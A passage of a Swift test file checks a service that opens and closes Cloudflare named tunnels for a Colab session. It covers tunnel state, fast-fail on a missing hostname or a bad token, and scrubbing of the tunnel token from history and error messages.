        let namedState = try #require(try JSONSerialization.jsonObject(with: try AtomicFileStore.readData(at: cfStateFile)) as? [String: Any])
        #expect((namedState["is_named"] as? NSNumber)?.boolValue == true)
        #expect((namedState["remote_port"] as? NSNumber)?.intValue == 8000)

        let dev = ColabDeviceIdentity(deviceID: "dev-named-check", deviceName: "TestMac")
        let truth = try await service.claimOrInspectRemoteShuttle(
            accountID: acct.id, sessionName: "sess-cf429", mode: .inspectOnly,
            device: dev, expectedEpoch: nil, handoffGraceSeconds: nil
        )
        #expect(truth.cloudflare?.active == true)
        #expect(truth.cloudflare?.publicURL == "https://llm.my-tunnel.example")
        #expect(truth.cloudflare?.remotePort == 8000)

        let historyContent = try String(contentsOf: historyDir.appendingPathComponent("sess-cf429.jsonl"), encoding: .utf8)
        #expect(!historyContent.contains(secretToken), "Named Tunnel token MUST be scrubbed from Colab CLI history")

        await service.closeCloudflareExposure(accountID: acct.id, sessionName: "sess-cf429")

        // Case 3: Named Tunnel connected without Public Hostname -> fast-fails after 1 attempt with actionable guidance
        try "".write(to: invokeLog, atomically: true, encoding: .utf8)
        try "named_no_hostname".write(to: modeFile, atomically: true, encoding: .utf8)
        do {
            _ = try await service.openCloudflareExposure(accountID: acct.id, sessionName: "sess-cf429", remotePort: 8000, exposureMinutes: 0)
            Issue.record("Expected .cloudflareTunnelFailed for missing hostname")
        } catch let err as ComputeBackendError {
            guard case .cloudflareTunnelFailed(let detail) = err else {
                Issue.record("Expected .cloudflareTunnelFailed, got \(err)")
                return
            }
            let d = try #require(detail)
            #expect(d.contains("Public Hostname"))
            #expect(!d.contains(secretToken))
        }
        let noHostInvokes = try String(contentsOf: invokeLog, encoding: .utf8).split(separator: "\n")
        #expect(noHostInvokes.count == 1, "Missing Public Hostname must fast-fail without redundant http2 retry")

        // Case 4: Named Tunnel bad token -> fast-fails after 1 attempt and NEVER leaks token
        try "".write(to: invokeLog, atomically: true, encoding: .utf8)
        try "named_bad_token".write(to: modeFile, atomically: true, encoding: .utf8)
        do {
            _ = try await service.openCloudflareExposure(accountID: acct.id, sessionName: "sess-cf429", remotePort: 8000, exposureMinutes: 0)
            Issue.record("Expected .cloudflareTunnelFailed for bad token")
        } catch let err as ComputeBackendError {
            guard case .cloudflareTunnelFailed(let detail) = err else {
                Issue.record("Expected .cloudflareTunnelFailed, got \(err)")
                return
            }
            let d = try #require(detail)
            #expect(d.contains("invalid") || d.contains("unauthorized"))
            #expect(!d.contains(secretToken), "Bad token diagnostic must NEVER leak raw CF_TUNNEL_TOKEN")
        }
        let badTokInvokes = try String(contentsOf: invokeLog, encoding: .utf8).split(separator: "\n")
        #expect(badTokInvokes.count == 1, "Invalid Named Tunnel token must fast-fail after attempt 1")

        await service.shutdownLocalSubprocessesOnly()
    }
}
